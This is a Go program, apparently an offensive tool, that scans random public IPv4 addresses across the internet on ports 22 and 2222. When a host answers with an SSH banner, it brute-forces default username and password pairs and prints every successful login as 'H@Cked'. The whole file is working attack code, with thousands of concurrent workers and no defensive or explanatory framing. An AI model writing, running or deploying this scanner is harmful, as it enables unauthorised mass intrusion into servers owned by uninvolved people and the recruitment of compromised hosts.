package main

import (
	"fmt"
	"log"
	"math/rand"
	"net"
	"strconv"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

var username []string = []string{"user", "root", "usr"}
var password []string = []string{"pass", "admin", "adm"}

func brutingSSH(target string) {
	checked_password := 0
	for _, u := range username {
		for _, p := range password {
			config := &ssh.ClientConfig{
				User: u,
				Auth: []ssh.AuthMethod{
					ssh.Password(p),
				},

				HostKeyCallback: ssh.InsecureIgnoreHostKey(),
			}
			conn, err := ssh.Dial("tcp", target, config)
			if err != nil {
				if checked_password == 0 {
					if strings.Contains(err.Error(), "password") {
						checked_password = 1
					} else {
						log.Printf("Failed connected to ssh: %v", err)
						return
					}
				}
				continue
			}

			fmt.Println("H@Cked %s@%s, pass: %s\n", u, target, p)
			conn.Close()
		}
	}
}

func checkSSH(target string, conn net.Conn) {
	conn.Write([]byte("pm"))
	bytebuf := make([]byte, 2048)
	l, err := conn.Read(bytebuf)
	if err != nil || l <= 0 {
		return
	}
	if strings.Contains(string(bytebuf), "SSH") {
		brutingSSH(target)
	}
}
func getRIP() string {
	for {
		var o1, o2, o3, o4 int
		o1 = rand.Intn(255)
		if o1 == 127 || o1 == 0 || o1 == 15 || o1 == 56 || o1 == 16 || o1 == 10 || o1 >= 224 || o1 == 6 || o1 == 7 || o1 == 11 || o1 == 21 || o1 == 22 || o1 == 26 || o1 == 28 || o1 == 29 || o1 == 30 || o1 == 33 || o1 == 49 || o1 == 50 || o1 == 55 || o1 == 214 || o1 == 215 {
			continue
		}
		o2 = rand.Intn(255)
		o3 = rand.Intn(255)
		o4 = rand.Intn(255)
		if (o1 == 192 && o2 == 168) || (o1 == 172 && o2 >= 16 && o2 < 32) || (o1 == 100 && o2 >= 64 && o2 < 127) || (o1 == 169 && o2 > 254) || (o1 == 198 && o2 >= 18 && o2 < 20) {
			continue
		}
		return strconv.Itoa(o1) + "." + strconv.Itoa(o2) + "." + strconv.Itoa(o3) + "." + strconv.Itoa(o4)
	}
}
func checkPorts(ports []string, ip string, isCanceled chan int) {
	rand.Seed(time.Now().UnixNano())
	var prt, target string
	for i := 0; i < len(ports); i += 1 {
		prt = ports[i]
		target = ip + ":" + prt
		conn, err := net.DialTimeout("tcp", target, time.Second*10)
		if err != nil {
			continue
		}
		checkSSH(target, conn)
		conn.Close()

	}
	isCanceled <- 1
}
func myScanner(ports []string) {
	workers := make([]chan int, 16384)
	for w := range workers {
		workers[w] = make(chan int)
		go checkPorts(ports, getRIP(), workers[w])
	}
	for {
		for w := 0; w < len(workers); w += 1 {
			select {
			case state := <-workers[w]:
				go checkPorts(ports, getRIP(), workers[w])
				_ = state
			default:
			}
			time.Sleep(time.Millisecond * 10)
		}
	}
}
func main() {
	myScanner([]string{"22", "2222"})
}
